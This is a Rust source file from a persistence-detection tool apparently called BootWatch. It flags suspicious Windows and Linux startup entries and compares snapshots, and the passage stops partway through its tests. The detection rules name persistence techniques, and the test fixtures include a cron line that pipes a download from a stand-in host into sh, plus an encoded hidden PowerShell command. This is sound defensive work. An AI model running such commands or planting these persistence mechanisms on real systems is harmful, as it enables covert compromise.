//! The two judgements BootWatch makes: which entries deserve a look (flags), and what
//! changed between two snapshots. Both are fixed rules, written out below, so the same
//! input always gives the same answer.

use crate::content;
use crate::model::{Entry, FileInfo, Kind, Signature, Snapshot};
use serde::Serialize;
use std::collections::HashMap;

// ---------------------------------------------------------------- flags

fn lower(s: &str) -> String {
    s.to_lowercase().replace('/', "\\")
}

/// The entry runs for every user or as a system account, not just for one user.
fn machine_wide(e: &Entry) -> bool {
    match e.kind {
        Kind::Service
        | Kind::Driver
        | Kind::Winlogon
        | Kind::BootExecute
        | Kind::AppInit
        | Kind::Lsa
        | Kind::Ifeo
        | Kind::WmiSubscription
        | Kind::TriggerService
        | Kind::RecoveryCommand
        | Kind::Accessibility
        | Kind::SignInProvider
        | Kind::PrintMonitor
        | Kind::TimeProvider
        | Kind::AppCert
        | Kind::NetshHelper => true,
        Kind::Run
        | Kind::RunOnce
        | Kind::ActiveSetup
        | Kind::LogonScript
        | Kind::CommandAutoRun
        | Kind::FileType
        | Kind::Office => e.location.starts_with("HKLM"),
        Kind::PowerShellProfile => !lower(&e.location).contains("\\users\\"),
        Kind::StartupFolder => lower(&e.location).contains("\\programdata\\"),
        Kind::Task => e.detail.as_deref().is_some_and(|d| {
            [
                "runs as SYSTEM",
                "runs as LOCAL SERVICE",
                "runs as NETWORK SERVICE",
            ]
            .iter()
            .any(|a| d.contains(a))
        }),
        _ => false,
    }
}

const SCRIPT_HOSTS: [&str; 7] = [
    "powershell.exe",
    "pwsh.exe",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "powershell",
    "pwsh",
];

/// The programs of the sign-in screen, and the name each one has inside its own file (which
/// stays the same when the file is copied over another one).
pub const SIGN_IN_TOOLS: [(&str, &str); 7] = [
    ("sethc.exe", "sethc"),
    ("utilman.exe", "utilman2"),
    ("osk.exe", "osk"),
    ("narrator.exe", "sr"),
    ("magnify.exe", "screenmagnifier"),
    ("displayswitch.exe", "displayswitch"),
    ("atbroker.exe", "atbroker"),
];

/// `Utilman2.exe.mui` -> `utilman2`
fn bare_name(original: &str) -> String {
    let l = original.to_lowercase();
    let l = l.strip_suffix(".mui").unwrap_or(&l);
    l.strip_suffix(".exe").unwrap_or(l).to_string()
}

/// A sign-in screen tool whose file is another program: the "sticky keys" trick, which gives
/// a command prompt as SYSTEM to anyone in front of the computer.
fn replaced_tool(e: &Entry) -> Option<&str> {
    let f = e.file.as_ref()?;
    let original = f.original_name.as_deref()?;
    let (exe, inside) = SIGN_IN_TOOLS
        .iter()
        .find(|(exe, _)| e.name.eq_ignore_ascii_case(exe))?;
    let found = bare_name(original);
    let own = exe.trim_end_matches(".exe");
    (found != *inside && found != own).then_some(original)
}

/// Why an entry deserves a look. An empty list means nothing stood out, not that it is safe.
pub fn flags(e: &Entry) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let cmd = e.command.to_lowercase();
    let windows_style = e.location.starts_with("HK")
        || e.location.contains('\\')
        || e.location.starts_with("Task Scheduler");

    match e.kind {
        Kind::Ifeo => out.push("runs in place of another program: rarely legitimate".into()),
        Kind::AppInit => {
            out.push("AppInit DLLs are loaded into most programs: rarely legitimate".into())
        }
        Kind::Preload | Kind::AppCert => {
            out.push("loaded into every program: rarely legitimate".into())
        }
        Kind::FileType => out.push(
            "changes what happens when programs or settings are opened: rarely legitimate".into(),
        ),
        Kind::Office if e.name == "Office test" => {
            out.push("a key Office reads but nothing legitimate creates".into())
        }
        Kind::RecoveryCommand => {
            out.push("runs a program as SYSTEM when a service fails: rarely used".into())
        }
        Kind::ComOverride
            if e.detail.as_deref().is_some_and(|d| {
                lower(d).contains("in place of c:\\windows\\")
                    || lower(d).contains("in place of %systemroot%\\")
                    || lower(d).contains("a class of windows")
            }) =>
        {
            out.push("takes the place of a part of Windows for this account".into())
        }
        Kind::Accessibility => {
            if let Some(original) = replaced_tool(e) {
                out.push(format!(
                    "this file is really another program ({original}): a known way to get in without a password"
                ));
            }
        }
        Kind::WmiSubscription => wmi_flags(e, &mut out),
        Kind::Winlogon | Kind::BootExecute
            if e.detail.as_deref() == Some("not the Windows default") =>
        {
            out.push("not the Windows default".into())
        }
        _ => {}
    }

    if let Some(f) = &e.file {
        file_flags(e, f, windows_style, &mut out);
    }

    // What the command line itself does.
    let program = program_name(&e.command);
    if SCRIPT_HOSTS.contains(&program.as_str())
        || e.file.as_ref().is_some_and(|f| {
            SCRIPT_HOSTS
                .iter()
                .any(|h| lower(&f.path).ends_with(&format!("\\{h}")))
        })
    {
        out.push(format!(
            "starts a script host ({})",
            program.trim_end_matches(".exe")
        ));
    }
    if cmd.contains("http://") || cmd.contains("https://") || cmd.contains("ftp://") {
        out.push("contains a web address".into());
    }
    out.extend(
        content::line_signs(&e.command)
            .iter()
            .map(|s| s.to_string()),
    );
    // An unquoted path with spaces: Windows tries each part up to a space first, so a
    // program planted at C:\Program.exe would run instead (a known way to gain rights).
    // Drivers are loaded by the kernel from the exact path, so spaces do not matter there.
    if windows_style
        && e.kind != Kind::Driver
        && machine_wide(e)
        && !e.command.trim_start().starts_with('"')
        && e.file.as_ref().is_some_and(|f| {
            let head = e.command.trim_start().split(".exe").next().unwrap_or("");
            f.path.contains(' ') && head.contains(' ') && !head.starts_with("COM handler")
        })
    {
        out.push(
            "path with spaces and no quotes: a program at an earlier space would run instead"
                .into(),
        );
    }
    let mut seen = std::collections::HashSet::new();
    out.retain(|f| seen.insert(f.clone()));
    out
}

fn wmi_flags(e: &Entry, out: &mut Vec<String>) {
    use crate::wmi::{NOT_BOUND, SCRIPT_IN_WMI, UNKNOWN_TYPE, class_of, runs_code};
    let detail = e.detail.as_deref().unwrap_or("");
    let bound = !detail.contains(NOT_BOUND);
    if bound && runs_code(class_of(e)) {
        out.push(
            "runs a program or script as SYSTEM when a Windows event happens: a known way to hide persistence"
                .into(),
        );
    }
    if bound && detail.contains(UNKNOWN_TYPE) {
        out.push("a WMI consumer type BootWatch does not know: what it does is not shown".into());
    }
    if e.command.contains(SCRIPT_IN_WMI) {
        out.push("the script is kept inside WMI, not in a file".into());
    }
}

/// Hidden folders in home folders that tools commonly install programs into.
const USUAL_HIDDEN: [&str; 20] = [
    ".local",
    ".cargo",
    ".config",
    ".npm",
    ".nvm",
    ".pyenv",
    ".rbenv",
    ".steam",
    ".var",
    ".dotnet",
    ".bun",
    ".deno",
    ".volta",
    ".sdkman",
    ".asdf",
    ".rustup",
    ".dropbox-dist",
    ".nix-profile",
    ".vscode",
    ".vscode-server",
];

fn is_script(path: &str) -> bool {
    let p = path.to_lowercase();
    [".ps1", ".psm1", ".vbs", ".js", ".wsf"]
        .iter()
        .any(|x| p.ends_with(x))
}

fn file_flags(e: &Entry, f: &FileInfo, windows_style: bool, out: &mut Vec<String>) {
    if !f.exists {
        out.push("the file it runs is missing".into());
    } else if f.sha256.is_none()
        && let Some(p) = f
            .problem
            .as_ref()
            .filter(|p| p.as_str() != crate::fileinfo::STORE_ALIAS)
    {
        out.push(format!("the file could not be checked: {p}"));
    }
    let intact = f.package.as_ref().is_some_and(|p| p.intact && !p.config);
    if let Some(p) = f.package.as_ref().filter(|p| !p.intact && !p.config) {
        out.push(format!(
            "not the file that the package {} installed: it was changed or replaced",
            p.name
        ));
    }
    // What a script of an installed package does is the package's business.
    if !intact {
        for sign in &f.signs {
            out.push(format!("the script {sign}"));
        }
    }
    match &f.signature {
        // Scripts are hardly ever signed: saying so for each one would hide what matters.
        Signature::Unsigned if is_script(&f.path) => {}
        Signature::Unsigned => out.push("not signed".into()),
        Signature::Invalid { reason } => {
            out.push(format!("signature does not check out: {reason}"))
        }
        _ => {}
    }
    let p = lower(&f.path);
    if windows_style {
        if p.contains("\\temp\\") || p.contains("\\tmp\\") || p.contains("\\downloads\\") {
            out.push("runs from a temporary or downloads folder".into());
        } else if machine_wide(e) && p.contains("\\users\\") {
            out.push("runs for the whole computer from inside a user's folder".into());
        }
        if p.contains("\\users\\public\\") || p.contains("\\$recycle.bin\\") {
            out.push("runs from a folder any user can write to".into());
        }
    } else {
        let path = f.path.as_str();
        if ["/tmp/", "/var/tmp/", "/dev/shm/"]
            .iter()
            .any(|t| path.starts_with(t))
        {
            out.push("runs from a temporary folder".into());
        } else if !matches!(e.kind, Kind::ShellStartup | Kind::SessionScript)
            && path.split('/').any(|c| {
                c.len() > 1 && c.starts_with('.') && c != ".." && !USUAL_HIDDEN.contains(&c)
            })
        {
            out.push("runs from a hidden folder".into());
        }
        if f.world_writable && f.exists {
            out.push("any user can change this file".into());
        }
    }
}

/// The program at the start of a command line, lower case, without its folder.
fn program_name(command: &str) -> String {
    let first = command.trim().trim_start_matches('"');
    first
        .split(['"', ' '])
        .next()
        .unwrap_or("")
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or("")
        .to_lowercase()
}

const HOSTS: [&str; 6] = [
    "cmd.exe",
    "cmd",
    "rundll32.exe",
    "rundll32",
    "regsvr32.exe",
    "regsvr32",
];

/// Entries hidden from `list` unless --all: the system's own, as far as that can be checked.
pub fn is_the_systems(e: &Entry) -> bool {
    e.packaged || is_microsoft(e)
}

/// Microsoft's own signed files, with no flags.
/// Not when Microsoft's file is only a host (cmd, a script host, rundll32) for something else.
pub fn is_microsoft(e: &Entry) -> bool {
    let p = program_name(&e.command);
    if SCRIPT_HOSTS.contains(&p.as_str()) || HOSTS.contains(&p.as_str()) {
        return false;
    }
    // Windows' own WMI subscription runs no file: recognised by its exact definition.
    if e.kind == Kind::WmiSubscription {
        return e
            .detail
            .as_deref()
            .is_some_and(|d| d.ends_with("; Windows default"));
    }
    matches!(&e.file, Some(FileInfo { signature: Signature::Signed { by, .. }, .. })
        if by.starts_with("Microsoft Windows") || by == "Microsoft Corporation")
}

// ---------------------------------------------------------------- changes

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum ChangeKind {
    New,
    Removed,
    Changed,
    /// Only the file changed, and it is still validly signed by the same signer: an update.
    Updated,
    /// In the baseline, not seen now, and the place it lives could not be read (or was not
    /// looked at) this time: it may still be there.
    Unchecked,
}

/// Said of an entry in a place the baseline never looked at: new to BootWatch, not
/// necessarily to the computer.
pub const FIRST_LOOK: &str = "the baseline did not look at this place";

#[derive(Debug, Clone, Serialize)]
pub struct Change {
    pub change: ChangeKind,
    /// The entry as it is now (as it was, for removed entries).
    pub entry: Entry,
    /// What is different, in words.
    pub what: Vec<String>,
    pub flags: Vec<String>,
}

#[derive(Debug, Clone, Serialize)]
pub struct Diff {
    pub baseline_at: String,
    pub checked_at: String,
    pub changes: Vec<Change>,
    /// Said when the two snapshots were not taken the same way.
    pub notes: Vec<String>,
}

impl Change {
    /// The system's own, unflagged, and in a place the baseline did not look at: after an
    /// upgrade of BootWatch there are hundreds of these, and none says anything changed.
    pub fn is_first_look(&self) -> bool {
        self.change == ChangeKind::New
            && self.what.iter().any(|w| w == FIRST_LOOK)
            && self.flags.is_empty()
            && is_the_systems(&self.entry)
    }
}

impl Diff {
    pub fn count(&self, k: ChangeKind) -> usize {
        self.changes.iter().filter(|c| c.change == k).count()
    }
    /// Changes that count: not updates, and not another account that is signed out now (its
    /// entries are in the baseline, and are compared again when it signs in).
    pub fn important(&self) -> usize {
        self.changes
            .iter()
            .filter(|c| c.change != ChangeKind::Updated)
            .filter(|c| !(c.change == ChangeKind::Unchecked && c.entry.kind == Kind::OtherUser))
            .count()
    }
}

/// Entry ids, with a counter added when the same id appears more than once (two identical
/// cron lines, for example) so each one is matched with its twin.
fn keyed(entries: &[Entry]) -> Vec<(String, &Entry)> {
    let mut seen: HashMap<String, usize> = HashMap::new();
    entries
        .iter()
        .map(|e| {
            let id = e.id();
            let n = seen.entry(id.clone()).or_default();
            *n += 1;
            (if *n == 1 { id } else { format!("{id}#{n}") }, e)
        })
        .collect()
}

fn signer(f: Option<&FileInfo>) -> String {
    match f.map(|f| &f.signature) {
        Some(Signature::Signed { by, .. }) => format!("signed by {by}"),
        Some(Signature::Unsigned) => "not signed".into(),
        Some(Signature::Invalid { reason }) => format!("bad signature ({reason})"),
        Some(Signature::NotChecked) | None => "not checked".into(),
    }
}

/// The same signer, whether found in the file or in a catalog (Windows moves files
/// between the two in updates).
fn same_signature(a: &Signature, b: &Signature) -> bool {
    match (a, b) {
        (Signature::Signed { by: x, .. }, Signature::Signed { by: y, .. }) => x == y,
        _ => a == b,
    }
}

/// The program's own name is the same, or one of the two runs could not read it (such as a
/// baseline saved by an older version): only a name that is there both times and differs
/// counts as a swap.
fn same_original_name(a: Option<&str>, b: Option<&str>) -> bool {
    match (a, b) {
        (Some(x), Some(y)) => x.eq_ignore_ascii_case(y),
        _ => true,
    }
}

/// Windows paths ignore case, Linux paths do not.
fn same_path(a: &str, b: &str) -> bool {
    if a.starts_with('/') {
        a == b
    } else {
        a.eq_ignore_ascii_case(b)
    }
}

fn compare(old: &Entry, new: &Entry) -> Option<(ChangeKind, Vec<String>)> {
    let mut what = Vec::new();
    if old.command != new.command {
        what.push(format!("command was: {}", old.command));
    }
    if old.detail != new.detail {
        what.push(format!(
            "was: {}",
            old.detail
                .as_deref()
                .filter(|d| !d.is_empty())
                .unwrap_or("(nothing)")
        ));
    }
    if old.definition.is_some() && new.definition.is_some() && old.definition != new.definition {
        what.push(
            match new.kind {
                Kind::WmiSubscription => {
                    "its definition changed (the consumer, a filter or a binding)"
                }
                Kind::Pam => "the sign-in rules that use it changed",
                _ => "its definition changed (the unit file or a drop-in)",
            }
            .into(),
        );
    }
    let (of, nf) = (old.file.as_ref(), new.file.as_ref());
    let mut file_only = false;
    match (of, nf) {
        (Some(a), Some(b)) if same_path(&a.path, &b.path) => {
            if a.exists && !b.exists {
                what.push("the file is now missing".into());
            } else if !a.exists && b.exists {
                what.push("the file is there again".into());
            } else if a.sha256.is_some() && b.sha256.is_some() {
                if a.sha256 != b.sha256 {
                    what.push("the file's contents changed".into());
                    file_only = true;
                }
            } else if a.exists
                && b.exists
                && (a.sha256 != b.sha256 || a.size != b.size || a.modified != b.modified)
            {
                // Without both hashes (unreadable, or too big), size and time are all there is.
                what.push("the file may have changed (it could not be hashed both times)".into());
            }
            if let (Some(x), Some(y)) = (a.mode, b.mode)
                && x != y
            {
                what.push(format!(
                    "its permissions changed from {:o} to {:o}",
                    x & 0o7777,
                    y & 0o7777
                ));
            }
            if !same_signature(&a.signature, &b.signature)
                && a.signature != Signature::NotChecked
                && b.signature != Signature::NotChecked
            {
                what.push(format!("was {}, now {}", signer(of), signer(nf)));
                file_only = false;
            }
        }
        (Some(a), Some(b)) => what.push(format!("the file was {}, now {}", a.path, b.path)),
        (Some(a), None) => what.push(format!(
            "no longer runs a file it can find (was {})",
            a.path
        )),
        (None, Some(b)) => what.push(format!("now runs {}", b.path)),
        (None, None) => {}
    }
    if what.is_empty() {
        return None;
    }
    // An update: same signer and the same program (its own name did not change). A file
    // swapped for another program by the same signer is a change, not an update.
    let signed_same = matches!(
        (of, nf),
        (Some(a), Some(b)) if matches!((&a.signature, &b.signature),
            (Signature::Signed { by: x, .. }, Signature::Signed { by: y, .. }) if x == y && x != "unknown signer")
            && same_original_name(a.original_name.as_deref(), b.original_name.as_deref())
    );
    if file_only
        && !signed_same
        && let (Some(a), Some(b)) = (of, nf)
        && a.original_name.is_some()
        && b.original_name.is_some()
        && !same_original_name(a.original_name.as_deref(), b.original_name.as_deref())
    {
        what.push(format!(
            "now a different program: {} (was {})",
            b.original_name.as_deref().unwrap_or("?"),
            a.original_name.as_deref().unwrap_or("?")
        ));
    }
    // Or an update of an installed package: everything the entry consists of is now exactly
    // what the package brought, and it came from the same package before.
    let package = |e: &Entry| {
        e.file
            .as_ref()
            .and_then(|f| f.package.as_ref())
            .map(|p| p.name.clone())
    };
    // The sign-in rules are not a package's: only the module file is, so a change in the
    // rules is never an update.
    let rules_same = new.kind != Kind::Pam || old.definition == new.definition;
    let packaged = old.packaged && new.packaged && package(old) == package(new) && rules_same;
    // Never an update when the new file has a flag of its own.
    let kind =
        if flags(new).is_empty() && (packaged || (file_only && what.len() == 1 && signed_same)) {
            ChangeKind::Updated
        } else {
            ChangeKind::Changed
        };
    Some((kind, what))
}

/// What changed from `old` to `new`.
pub fn diff(old: &Snapshot, new: &Snapshot) -> Diff {
    let before: HashMap<String, &Entry> = keyed(&old.entries).into_iter().collect();
    let after = keyed(&new.entries);
    let mut changes = Vec::new();
    for (id, e) in &after {
        match before.get(id) {
            None => changes.push(Change {
                change: ChangeKind::New,
                entry: (*e).clone(),
                what: if e.kind.looked_for_in(old) {
                    Vec::new()
                } else {
                    vec![FIRST_LOOK.into()]
                },
                flags: flags(e),
            }),
            Some(o) => {
                if let Some((change, what)) = compare(o, e) {
                    changes.push(Change {
                        change,
                        entry: (*e).clone(),
                        what,
                        flags: flags(e),
                    });
                }
            }
        }
    }
    let now: std::collections::HashSet<&String> = after.iter().map(|(id, _)| id).collect();
    for (id, e) in keyed(&old.entries) {
        if !now.contains(&id) {
            // Not seen is not gone when its place could not be read this time.
            let (change, what) = if !e.kind.looked_for_in(new) {
                (
                    ChangeKind::Unchecked,
                    vec![format!(
                        "the newer snapshot did not look at {}s",
                        e.kind.label()
                    )],
                )
            } else if new.incomplete.contains(&e.kind) {
                (
                    ChangeKind::Unchecked,
                    vec![format!(
                        "not seen now, but some {} places could not be read this time (see Unreadable): it may still be there",
                        e.kind.label()
                    )],
                )
            } else {
                (ChangeKind::Removed, Vec::new())
            };
            changes.push(Change {
                change,
                entry: e.clone(),
                what,
                flags: Vec::new(),
            });
        }
    }
    let order = |k: ChangeKind| match k {
        ChangeKind::New => 0,
        ChangeKind::Changed => 1,
        ChangeKind::Removed => 2,
        ChangeKind::Unchecked => 3,
        ChangeKind::Updated => 4,
    };
    changes.sort_by(|a, b| {
        (order(a.change), a.entry.kind, a.entry.name.to_lowercase()).cmp(&(
            order(b.change),
            b.entry.kind,
            b.entry.name.to_lowercase(),
        ))
    });

    let mut notes = Vec::new();
    if old.os != new.os || old.scope != new.scope {
        notes.push(format!(
            "the two snapshots are of different systems ({} {}, and {} {})",
            old.os, old.scope, new.os, new.scope
        ));
    }
    if old.version != new.version && !changes.is_empty() {
        notes.push(format!(
            "the baseline was saved by BootWatch {}: this version ({}) finds more, such as the script behind a command, so some entries differ for that reason only",
            old.version, new.version
        ));
    }
    // New entries of a kind the baseline did not look at, or could not fully read.
    let mut not_looked: Vec<&str> = Vec::new();
    let mut new_kinds: Vec<Kind> = changes
        .iter()
        .filter(|c| c.change == ChangeKind::New)
        .map(|c| c.entry.kind)
        .collect();
    new_kinds.dedup();
    for k in new_kinds {
        if !k.looked_for_in(old) {
            not_looked.push(k.label());
        } else if old.incomplete.contains(&k) {
            notes.push(format!(
                "some {} places could not be read when the baseline was saved: entries there may show as new",
                k.label()
            ));
        }
    }
    if !not_looked.is_empty() {
        notes.push(format!(
            "the baseline was saved by a BootWatch that did not look at some places yet ({}): what is there shows as new this once (`bootwatch accept` records it)",
            not_looked.join(", ")
        ));
    }
    if old.elevated != new.elevated {
        let (a, b) = if old.elevated {
            ("with", "without")
        } else {
            ("without", "with")
        };
        notes.push(format!(
            "the baseline was taken {a} administrator (root) rights and this check {b}: entries only one of them can read show as new or removed"
        ));
    }
    Diff {
        baseline_at: old.collected_at.clone(),
        checked_at: new.collected_at.clone(),
        changes,
        notes,
    }
}

/// Before a snapshot is accepted as the baseline: puts back the entries that could not be
/// checked, so they are not forgotten while their place cannot be read. Returns how many.
pub fn keep_unchecked(snap: &mut Snapshot, d: &Diff) -> usize {
    let kept: Vec<Entry> = d
        .changes
        .iter()
        .filter(|c| c.change == ChangeKind::Unchecked)
        .map(|c| c.entry.clone())
        .collect();
    let n = kept.len();
    snap.entries.extend(kept);
    n
}

#[cfg(test)]
mod tests {
    use super::*;

    pub fn file(path: &str, sha: &str, sig: Signature) -> FileInfo {
        FileInfo {
            exists: true,
            size: Some(1),
            modified: Some("2026-01-01T00:00:00Z".into()),
            sha256: Some(sha.into()),
            signature: sig,
            ..FileInfo::at(path)
        }
    }

    fn entry(kind: Kind, location: &str, name: &str, command: &str, f: Option<FileInfo>) -> Entry {
        Entry {
            kind,
            location: location.into(),
            name: name.into(),
            command: command.into(),
            detail: None,
            file: f,
            definition: None,
            packaged: false,
        }
    }

    fn signed(by: &str) -> Signature {
        Signature::Signed {
            by: by.into(),
            catalog: false,
        }
    }

    fn snap(entries: Vec<Entry>) -> Snapshot {
        Snapshot {
            schema: 1,
            tool: "bootwatch".into(),
            version: "0".into(),
            os: "windows".into(),
            scope: "this computer".into(),
            collected_at: "2026-12-01T00:00:00Z".into(),
            elevated: false,
            entries,
            gaps: Vec::new(),
            sources: None,
            incomplete: Vec::new(),
        }
    }

    const RUN: &str = r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run";

    #[test]
    fn new_removed_changed_and_updated() {
        let app = entry(
            Kind::Run,
            RUN,
            "App",
            r#""C:\App\app.exe""#,
            Some(file(r"C:\App\app.exe", "a", signed("App Ltd"))),
        );
        let gone = entry(Kind::Run, RUN, "Old", r"C:\Old\old.exe", None);
        let tool = entry(
            Kind::Run,
            RUN,
            "Tool",
            r"C:\Tool\t.exe",
            Some(file(r"C:\Tool\t.exe", "t", Signature::Unsigned)),
        );
        let old = snap(vec![app.clone(), gone, tool.clone()]);

        let mut app2 = app.clone();
        app2.file = Some(file(r"C:\App\app.exe", "b", signed("App Ltd"))); // an update by the same signer
        let mut tool2 = tool.clone();
        tool2.file = Some(file(r"C:\Tool\t.exe", "u", Signature::Unsigned)); // unsigned and changed
        let new_one = entry(
            Kind::Run,
            RUN,
            "Updater",
            r"C:\Users\me\AppData\Local\Temp\u.exe",
            None,
        );
        let new = snap(vec![app2, tool2, new_one]);

        let d = diff(&old, &new);
        let kinds: Vec<(ChangeKind, &str)> = d
            .changes
            .iter()
            .map(|c| (c.change, c.entry.name.as_str()))
            .collect();
        assert_eq!(
            kinds,
            [
                (ChangeKind::New, "Updater"),
                (ChangeKind::Changed, "Tool"),
                (ChangeKind::Removed, "Old"),
                (ChangeKind::Updated, "App"),
            ]
        );
        assert_eq!(d.important(), 3);
        assert_eq!(d.changes[1].what, ["the file's contents changed"]);
    }

    #[test]
    fn a_swap_for_another_program_by_the_same_signer_is_a_change() {
        let mut f = file(
            r"C:\Windows\System32\svc.exe",
            "1",
            signed("Microsoft Windows"),
        );
        f.original_name = Some("svc.exe".into());
        let a = entry(
            Kind::Service,
            "HKLM",
            "Svc",
            r"C:\Windows\System32\svc.exe",
            Some(f.clone()),
        );
        let mut b = a.clone();
        let mut g = f.clone();
        g.sha256 = Some("2".into());
        g.original_name = Some("Cmd.Exe".into());
        b.file = Some(g.clone());
        let d = diff(&snap(vec![a.clone()]), &snap(vec![b]));
        assert_eq!(d.changes[0].change, ChangeKind::Changed);
        assert!(
            d.changes[0]
                .what
                .iter()
                .any(|w| w.contains("now a different program: Cmd.Exe"))
        );
        // the same program, updated: an update (case of the name does not matter)
        let mut c = a.clone();
        g.original_name = Some("SVC.EXE".into());
        c.file = Some(g);
        assert_eq!(
            diff(&snap(vec![a]), &snap(vec![c])).changes[0].change,
            ChangeKind::Updated
        );
    }

    #[test]
    fn a_new_signer_is_a_change_not_an_update() {
        let a = entry(
            Kind::Run,
            RUN,
            "App",
            "app.exe",
            Some(file(r"C:\a.exe", "1", signed("App Ltd"))),
        );
        let mut b = a.clone();
        b.file = Some(file(r"C:\a.exe", "2", signed("Someone Else")));
        let d = diff(&snap(vec![a]), &snap(vec![b]));
        assert_eq!(d.changes[0].change, ChangeKind::Changed);
        assert!(d.changes[0].what.iter().any(|w| w.contains("Someone Else")));
    }

    #[test]
    fn same_state_is_no_change_and_case_does_not_matter() {
        let a = entry(
            Kind::Service,
            r"HKLM\SYSTEM\CurrentControlSet\Services",
            "Svc",
            "x.exe",
            None,
        );
        let mut b = a.clone();
        b.name = "SVC".into();
        assert!(
            diff(&snap(vec![a.clone()]), &snap(vec![b]))
                .changes
                .is_empty()
        );
        // the same command with a different detail is a change
        let mut c = a.clone();
        c.detail = Some("turned off in Task Manager".into());
        let d = diff(&snap(vec![a]), &snap(vec![c]));
        assert_eq!(d.changes[0].what, ["was: (nothing)"]);
    }

    #[test]
    fn renewed_windows_tasks_are_not_changes_unless_they_run_something_else() {
        let loc = r"Task Scheduler \SoftLanding\S-1-5-21-1";
        let a = entry(
            Kind::Task,
            loc,
            "SoftLandingDeferralTask-{737bd912-582e-481b-84bc-27e8a7b4634e}",
            "COM handler {AF28889E-B0FD-494C-9FB0-D3B058A96B34}",
            None,
        );
        let mut b = a.clone();
        b.name = "SoftLandingDeferralTask-{11111111-2222-3333-4444-555555555555}".into();
        assert!(
            diff(&snap(vec![a.clone()]), &snap(vec![b.clone()]))
                .changes
                .is_empty()
        );
        b.command = r"C:\Users\me\x.exe".into();
        let d = diff(&snap(vec![a]), &snap(vec![b]));
        assert_eq!(d.changes[0].change, ChangeKind::Changed);
    }

    #[test]
    fn twins_are_matched_one_to_one() {
        let line = entry(Kind::Cron, "/etc/crontab", "* * * * * root x", "x", None);
        let d = diff(&snap(vec![line.clone()]), &snap(vec![line.clone(), line]));
        assert_eq!(d.changes.len(), 1);
        assert_eq!(d.changes[0].change, ChangeKind::New);
    }

    #[test]
    fn notes_when_snapshots_differ() {
        let a = snap(vec![]);
        let mut b = snap(vec![]);
        b.elevated = true;
        assert!(diff(&a, &b).notes[0].contains("without administrator"));
    }

    #[test]
    fn flags_follow_the_rules() {
        let temp = entry(
            Kind::Run,
            RUN,
            "x",
            r"C:\Users\me\AppData\Local\Temp\x.exe",
            Some(file(
                r"C:\Users\me\AppData\Local\Temp\x.exe",
                "1",
                Signature::Unsigned,
            )),
        );
        assert_eq!(
            flags(&temp),
            ["not signed", "runs from a temporary or downloads folder"]
        );

        // a per-user app in AppData, signed, from HKCU: nothing stands out
        let user_app = entry(
            Kind::Run,
            RUN,
            "Chat",
            r"C:\Users\me\AppData\Local\Chat\chat.exe",
            Some(file(
                r"C:\Users\me\AppData\Local\Chat\chat.exe",
                "1",
                signed("Chat Inc"),
            )),
        );
        assert!(flags(&user_app).is_empty());

        // the same file as a service is worth a look
        let mut svc = user_app.clone();
        svc.kind = Kind::Service;
        assert_eq!(
            flags(&svc),
            ["runs for the whole computer from inside a user's folder"]
        );

        let ps = entry(
            Kind::Task,
            r"Task Scheduler \",
            "t",
            r#""C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -w hidden -enc SQBFAFgA"#,
            Some(file(
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "1",
                signed("Microsoft Windows"),
            )),
        );
        assert_eq!(
            flags(&ps),
            [
                "starts a script host (powershell)",
                "hidden (encoded) PowerShell command"
            ]
        );

        let missing = entry(
            Kind::Run,
            RUN,
            "gone",
            r"C:\gone.exe",
            Some(FileInfo {
                exists: false,
                ..file(r"C:\gone.exe", "", Signature::NotChecked)
            }),
        );
        assert_eq!(flags(&missing), ["the file it runs is missing"]);
        let gone_temp = entry(
            Kind::Run,
            RUN,
            "t",
            r"C:\Users\me\AppData\Local\Temp\t.exe",
            Some(FileInfo {
                exists: false,
                ..file(
                    r"C:\Users\me\AppData\Local\Temp\t.exe",
                    "",
                    Signature::NotChecked,
                )
            }),
        );
        assert_eq!(
            flags(&gone_temp),
            [
                "the file it runs is missing",
                "runs from a temporary or downloads folder"
            ]
        );

        let cron = entry(
            Kind::Cron,
            "/etc/cron.d",
            "x",
            "curl -s http://example.invalid/x | sh",
            None,
        );
        assert_eq!(
            flags(&cron),
            ["contains a web address", "downloads and runs a script"]
        );

        let hidden = entry(
            Kind::Systemd,
            "/etc/systemd/system/multi-user.target.wants",
            "a.service",
            "/opt/.cache/a",
            Some(file("/opt/.cache/a", "1", Signature::NotChecked)),
        );
        assert_eq!(flags(&hidden), ["runs from a hidden folder"]);
        let mut ww = file("/usr/local/bin/b", "1", Signature::NotChecked);
        ww.world_writable = true;
        let writable = entry(
            Kind::Systemd,
            "/etc/systemd/system/multi-user.target.wants",
            "b.service",
            "/usr/local/bin/b",
            Some(ww),
        );
        assert_eq!(flags(&writable), ["any user can change this file"]);
    }

    #[test]
    fn definitions_permissions_and_unhashed_files() {
        let mut a = entry(
            Kind::Systemd,
            "/etc/systemd/system/multi-user.target.wants",
            "x.service",
            "/usr/bin/x",
            None,
        );
        a.definition = Some("1".into());
        let mut b = a.clone();
        b.definition = Some("2".into());
        assert!(
            diff(&snap(vec![a]), &snap(vec![b])).changes[0].what[0].contains("definition changed")
        );

        let mut f = file("/etc/rc.local", "1", Signature::NotChecked);
        f.mode = Some(0o100644);
        let a = entry(
            Kind::RcLocal,
            "/etc",
            "rc.local",
            "/etc/rc.local",
            Some(f.clone()),
        );
        let mut b = a.clone();
        f.mode = Some(0o100755);
        b.file = Some(f);
        assert_eq!(
            diff(&snap(vec![a]), &snap(vec![b])).changes[0].what,
            ["its permissions changed from 644 to 755"]
        );

        let mut big = file(r"C:\big.exe", "", Signature::NotChecked);
        big.sha256 = None;
        let a = entry(Kind::Run, RUN, "big", r"C:\big.exe", Some(big.clone()));
        let mut b = a.clone();
        big.size = Some(2);
        b.file = Some(big);
        assert!(
            diff(&snap(vec![a]), &snap(vec![b])).changes[0].what[0].contains("may have changed")
        );
    }

    #[test]
    fn flag_details() {
        assert!(
            content::encoded_switch("-e")
                && content::encoded_switch("-En")
                && content::encoded_switch("/encodedCommand")
                && content::encoded_switch("-ec")
        );
        assert!(
            !content::encoded_switch("-ep")
                && !content::encoded_switch("-executionpolicy")
                && !content::encoded_switch("enc")
                && !content::encoded_switch("-")
        );
        let sha = entry(
            Kind::Cron,
            "/etc/crontab",
            "x",
